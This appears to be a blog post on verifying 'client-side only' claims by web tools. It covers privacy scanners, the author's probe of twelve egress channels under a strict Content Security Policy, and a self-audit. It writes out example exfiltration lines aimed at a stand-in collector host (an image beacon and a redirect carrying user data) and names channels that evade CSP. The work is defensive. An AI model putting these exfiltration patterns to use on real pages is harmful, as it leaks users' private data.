---
title: "“Your Data Never Leaves Your Browser” Is a Claim. Here's How to Verify It."
slug: how-to-verify-a-client-side-only-claim
date: 2026-12-14
summary: "Plenty of web tools promise that everything you type or upload stays on your machine. I went looking for a scanner that can prove that claim for a given URL. There isn't one — but there is a stack of partial checks, a browser-enforced policy that does most of the work, and two escape hatches worth knowing about. I probed twelve egress channels against a strict policy to see which ones actually hold."
tags: [javascript, analytics]
card: 12 egress channels probed · 2 canaries got out · no scanner proves the claim
pinned: false
---

"100% client-side — your files never leave your browser." That badge is on PDF tools, JSON formatters, image compressors, and, as of this week, [a phone-bill parser I built myself](/blog/carrier-bill-dashboard-parsing-pdfs-in-the-browser/). It is exactly the right architecture for sensitive documents. It is also, on most sites that display it, an unverified assertion in a landing-page hero.

So I asked the obvious question: is there a tool where you paste a URL and get back a report on whether the claim is true? I went looking. The answer is no — not because nobody built good scanners, but because of what the claim actually asserts. This post is the research: what the existing tools do measure, why none of them can prove a zero-upload claim, what browser enforcement can prove, and the two channels that escaped even a strict policy when I probed them myself.

**TL;DR**

- No URL scanner proves "your data stays client-side." Scanners observe a page *load*; the claim is about what happens after you type, upload, and click.
- Blacklight, Webbkoll, PrivacyScore, and urlscan.io are still worth running — they catch trackers, third-party requests, and keystroke capture. A bad result is damning; a clean result is only a starting point.
- The strongest evidence is enforcement, not observation: a strict Content Security Policy makes the *browser* block egress, so you don't have to trust the site's code.
- I probed 12 egress channels against a strict policy in Chromium 156. Nine were blocked or never connected, one was inconclusive in my sandbox, and two canaries got out: a same-origin image request (`'self'` is still a destination) and a top-level navigation (CSP doesn't govern where the tab goes).
- Chrome 152's `Connection-Allowlist` header closes most of the remaining gaps, but it's Chromium-only and header-only — which excludes GitHub Pages. A December 2026 individual Internet-Draft proposes a machine-readable `Client-Only-Processing` declaration; it is not a standard and proves nothing by itself.

## First, pin down the claim

"Client-side only" gets used loosely, so before verifying anything, decide which claim you're testing. The strong version, the one worth paying attention to, is:

> After the page and its assets load, nothing you enter or upload — and nothing derived from it — is transmitted anywhere, except through an export you explicitly trigger (a download, a copy, a share sheet).

That definition has teeth. Analytics pings count as transmissions. Error reports count. A request to the site's *own* server counts — first-party is still off your machine. Local storage is allowed by this definition (the data stays with you), but it's a separate question worth asking: a tool that silently persists your documents in IndexedDB forever is client-side and still not great. And the initial page load itself obviously talks to the server; the claim starts after that.

Weaker versions — "we don't store your files," "processing happens in your browser" (while telemetry flows freely), "end-to-end encrypted" (a different and legitimate architecture where ciphertext does leave) — are different claims. Half of verification is refusing to let a site swap definitions mid-conversation.

## The scanners, and what they actually measure

Four established tools take a URL and report on privacy behavior, plus two header graders. All of them are useful. None of them test the claim above.

| Tool | What it observes | The blind spot for zero-upload claims |
| --- | --- | --- |
| [Blacklight](https://themarkup.org/blacklight) (The Markup) | Loads the page in a headless browser; reports ad trackers, third-party cookies, canvas fingerprinting, session recording, and keystroke capture (it types sample text into forms and watches whether it leaves before submit) | One page load, no file upload, no clicking through the actual workflow |
| [Webbkoll](https://webbkoll.5july.net/) (5th of July Foundation) | Third-party requests, cookies, storage, HTTPS and security headers, from a no-interaction visit — "nothing is clicked, no consent is given" | Explicitly a single-page, no-interaction snapshot; its own docs say a good result doesn't mean everything is well |
| [PrivacyScore](https://github.com/privacyscore/privacyscore/) | Broader security/privacy checks, tracker detection, list comparison and periodic rescans (the public portal was unreachable when I checked on 14 December 2026; the open-source code remains) | Same load-only observation model, aimed at benchmarking sites against each other |
| [urlscan.io](https://urlscan.io) | Full request/domain/IP inventory, screenshot, DOM snapshot | Built for malicious-URL analysis; public scans are public, so never submit a URL carrying tokens |
| Mozilla Observatory / Google CSP Evaluator | Grades security headers; evaluates a pasted CSP directive by directive | Reads the policy, never exercises the page with data |

For research-grade measurement there's also [OpenWPM](https://github.com/openwpm/OpenWPM), the Firefox-based framework behind large-scale tracking studies — excellent instrumentation, but it's a crawler you operate, not a paste-a-URL verdict.

The pattern: every one of these observes a *load*. The zero-upload claim is about *interaction*. A scanner doesn't upload your PDF, doesn't click "convert," doesn't wait ten minutes for a delayed beacon, and doesn't know which of the page's features to exercise. Keystroke capture is the one partial exception — Blacklight typing into forms is genuinely interaction-shaped — but a file-processing tool's dangerous moment is the upload handler, and no scanner feeds it a file.

There's a deeper problem than coverage. Black-box observation can only ever show that exfiltration *didn't happen during the test*. Code can behave for scanners and misbehave for you: fingerprint the visitor, wait for a specific file type, trigger on a date, or simply be replaced tomorrow — the server that served clean code to the scanner owes you nothing on your next visit. Absence of evidence in a snapshot is not evidence of absence in general. That's not a criticism of the scanners; it's the nature of the claim. A bad scan result is conclusive. A clean one is a hypothesis.

## Enforcement beats observation

The way out is to stop asking "did the code send anything?" and start asking "could the code send anything if it wanted to?" That's what Content Security Policy is for. A strict CSP is enforced by the browser engine, below the page's JavaScript, so even malicious or compromised code on the page runs into it.

The directive everyone quotes is `connect-src 'none'`, which blocks the programmatic channels: `fetch()`, `XMLHttpRequest`, `WebSocket`, `EventSource`, `navigator.sendBeacon()`, and `<a ping>`. But `connect-src` is one door in a hallway. Data can also leave as an image URL (`new Image().src = "https://collector.example/px?d=..."`), a form post, a script/style/font/media load, a frame, a worker, or a prefetch — each governed by its own directive, most falling back to `default-src`. Two directives are notorious traps: `form-action` and `base-uri` do **not** fall back to `default-src`, so a policy that looks locked down can still let a form post anywhere and let an injected `<base>` tag repoint every relative URL.

Rather than take the spec's word for it, I probed it. I served a page under a strict policy modeled on my carrier-bill-dashboard's (with `'unsafe-inline'` added to `script-src` so the probe itself could run; the dashboard pins its inline script by hash instead), pointed every channel at a collector origin with a canary string, and recorded what arrived. Chromium 156, 14 December 2026:

| Channel | Result |
| --- | --- |
| `fetch()` POST, cross-origin | Blocked by `connect-src 'none'` |
| `navigator.sendBeacon()`, cross-origin | Blocked — and note `sendBeacon` still returned `true`. The API reports "queued," not "delivered" |
| `WebSocket`, cross-origin | Blocked by `connect-src 'none'` |
| `<img>` beacon, cross-origin | Blocked by `img-src 'self' data:` |
| `<script>` load, cross-origin | Blocked by `script-src` |
| Form POST, cross-origin | Blocked by `form-action 'none'` (the target iframe was separately blocked by `frame-src` falling back to `default-src`) |
| Worker, cross-origin | Constructor threw — cross-origin workers are refused regardless of CSP, so this row proves nothing about the policy |
| `<link rel=prefetch>`, cross-origin | Blocked by `default-src 'self'` |
| `<link rel=preconnect>`, cross-origin | No connection observed under CSP; the no-CSP control connected immediately. Chrome's own guidance still lists resource hints as outside CSP's coverage, so treat this as browser-dependent, not guaranteed |
| `<img>` beacon, **same-origin** | **Reached the server log, canary intact** |
| `window.open()` navigation, cross-origin | **Reached the collector, canary intact** |
| WebRTC ICE/STUN | Inconclusive in my sandbox — no server-reflexive candidates were gathered even in the no-CSP control, so the test couldn't exercise the channel |

Two escapes, both instructive.

**`'self'` is a destination.** `img-src 'self'` stops third-party beacons, but a same-origin image request with your data in the query string sails through and lands in the site's own server logs. Any directive set to `'self'` — images, scripts, styles, fonts, media, frames, workers — is a potential same-origin exfiltration channel if the code turns hostile or gets compromised. For a strict zero-egress posture after load, the honest values are `'none'`, `data:`, and `blob:` wherever the app can live with them, with `'self'` reserved for assets that genuinely must load — ideally all of them during initial page load, before any user data exists on the page.

**CSP doesn't govern navigation.** Where the tab goes — `window.location`, `window.open()`, a clicked link, a meta refresh — is outside CSP; the `navigate-to` directive that would have covered it was dropped from CSP Level 3 and never shipped. A script determined to leak can redirect you to `https://collector.example/?d=<your data>` and no CSP will stop it. The mitigation isn't a directive; it's that a redirect is *visible* — the user sees the tab leave — plus auditable code with no reason to navigate anywhere. (User-clicked external links are the export exception working as intended; check they carry `rel="noopener noreferrer"` so the destination doesn't even learn the referring URL.)

WebRTC is the third known gap: `RTCPeerConnection` ICE gathering contacts STUN/TURN servers over UDP, outside `connect-src`, and the proposed CSP `webrtc` directive is spec-only with no browser enforcing it as of late 2026. DNS prefetch is similar in spirit — a lookup for `canary.collector.example` is visible to whoever runs that domain's DNS, even if nothing else loads. My sandbox couldn't demonstrate either channel end-to-end, so I'm resting those two rows on vendor documentation rather than my own measurement, and the post says so because that's the standard I'm arguing for.

## The newer machinery: Connection-Allowlist and a proposed declaration

Two 2026 developments aim at exactly these gaps.

Chrome 152 (September 2026) shipped **`Connection-Allowlist`**, a response header that puts a document or worker in a network sandbox: one allowlist checked at the network layer for *all* outbound connections — fetches, subresources, beacons, navigations, redirects, resource hints, Speculation Rules, WebSocket, WebTransport, and WebRTC (blocked by default, as are redirects). Chrome's announcement is blunt about why it exists: CSP "does not exhaustively cover all web platform APIs, omitting mechanisms like DNS prefetch, navigations, WebRTC, and more." For a zero-upload tool, `Connection-Allowlist: (response-origin)` plus a strict CSP is close to a complete enforcement story — in Chromium. It's a header, so it can't be delivered from a `<meta>` tag, and Firefox and Safari don't enforce it. Which brings up the hosting constraint: GitHub Pages doesn't let you set response headers at all, so Pages-hosted tools (mine included) get meta-tag CSP only — and meta CSP silently ignores `frame-ancestors`, `report-uri`, and `sandbox`, and only applies to content after the tag. The egress directives that matter here do work from meta; the clickjacking one doesn't.

Separately, an individual Internet-Draft from December 2026 (`draft-ayoub-http-client-only-processing`, expires June 2027, explicitly *not* an IETF consensus standard) proposes a `Client-Only-Processing` response header — a machine-readable declaration of zero-upload mode, paired with a `/.well-known/` manifest of asset hashes that an auditor can cross-check against the effective CSP. The interesting part isn't the header; a header is just a claim with better formatting, and the draft says so itself. The interesting part is the verification procedure around it: parse every directive including the no-fallback traps, probe the browser's actual enforcement, hash the shipped code. That's the right shape for the tool I went looking for. It just doesn't exist as a finished, adopted thing yet.

## Auditing my own tool against this

Fair's fair: here's carrier-bill-dashboard's actual policy, from its `index.html`:

```
default-src 'self'; script-src 'self' 'sha256-…'; style-src 'self' 'unsafe-inline';
img-src 'self' data:; connect-src 'none'; worker-src 'self';
base-uri 'self'; form-action 'none'; object-src 'none'
```

Against the checklist: programmatic egress is `'none'`, forms are `'none'`, objects are `'none'`, frames/media/fonts/manifest fall back to `default-src 'self'`, the PDF.js worker is same-origin and vendored, there are no third-party scripts, no analytics, no error reporting, no service worker, and the source is public so the code that runs is the code you can read. The residual channels are the two from the probe: same-origin subresource beacons (possible in principle under `'self'`, absent in the audited code) and navigation/WebRTC/DNS (outside CSP, absent in the code, and a redirect would be visible). Tightening candidates for a future version: `img-src data: blob:` if the app can give up same-origin images after load, and `base-uri 'none'`. That's a stronger position than most "100% client-side" badges — and it's still "enforced where the platform allows, auditable where it doesn't," not a mathematical proof. Any tool claiming more than that is overselling.

## How to check a tool yourself

Five-minute version, before you drop a sensitive file into anything:

1. Open DevTools → Network, clear it, then use the tool with dummy data. Any request after load — especially POSTs, beacons, or third-party domains — breaks the strong claim. (Filter to Fetch/XHR and WS first, then look at Img.)
2. Flip the Network tab to **Offline** after load and repeat. A genuinely client-side tool keeps working.
3. View source and find the CSP (header or meta). You're looking for `connect-src 'none'` or `'self'`-only, `form-action 'none'` or `'self'`, and no third-party script origins. No CSP at all means the claim rests entirely on the code behaving.
4. Run Blacklight or Webbkoll on the URL. Trackers or session recording on a "private, local-only" tool ends the conversation.

Deeper version, for a tool you'll trust repeatedly: inventory every script origin and check for Subresource Integrity hashes on anything cross-origin; check Application → Service Workers and Storage for persistence you didn't expect; read the source if it's public and confirm the deployed assets match (hashes, or a reproducible build); and re-check after updates, because the claim is only ever about the code served *today*.

And if you're the one making the claim: say exactly which version you mean, ship the strictest CSP your app survives, vendor your dependencies instead of loading them from a CDN, skip analytics and error reporting on the tool page, publish the source, and give people fictional demo data so they can verify before trusting. Enforcement plus auditability is the whole game. A badge is neither.

## Sources

- [Blacklight, The Markup](https://themarkup.org/blacklight)
- [Webbkoll about/limitations, 5th of July Foundation](https://webbkoll.5july.net/en/about)
- [PrivacyScore source](https://github.com/privacyscore/privacyscore/) (public portal unreachable when checked, 14 December 2026)
- [urlscan.io documentation](https://docs.urlscan.io/)
- [OpenWPM](https://github.com/openwpm/OpenWPM)
- [CSP directives and fallbacks](https://centralcsp.com/en/docs/web-security/policies/content-security-policy/introduction/csp-directives)
- [CSP meta tag vs header](https://centralcsp.com/en/blog/csp-meta-tags-vs-headers)
- [Subresource Integrity, MDN](https://developer.mozilla.org/en-US/docs/Web/Security/Defenses/Subresource_Integrity)
- [Connection allowlists announcement, Chrome for Developers (September 2026)](https://developer.chrome.com/blog/connection-allowlist-announcement?hl=en)
- [Restrict outbound connections with Connection Allowlists, Chrome for Developers](https://developer.chrome.com/docs/modern-web-guidance/guides/security/restrict-outbound-connections)
- [draft-ayoub-http-client-only-processing (individual Internet-Draft, December 2026)](https://datatracker.ietf.org/doc/draft-ayoub-http-client-only-processing/01/)
- [Custom headers on static hosts (GitHub Pages limits)](https://dropto.run/blog/headers-static-site)
- [carrier-bill-dashboard](https://enonymous1.github.io/carrier-bill-dashboard/) and [its source](https://github.com/enonymous1/carrier-bill-dashboard)
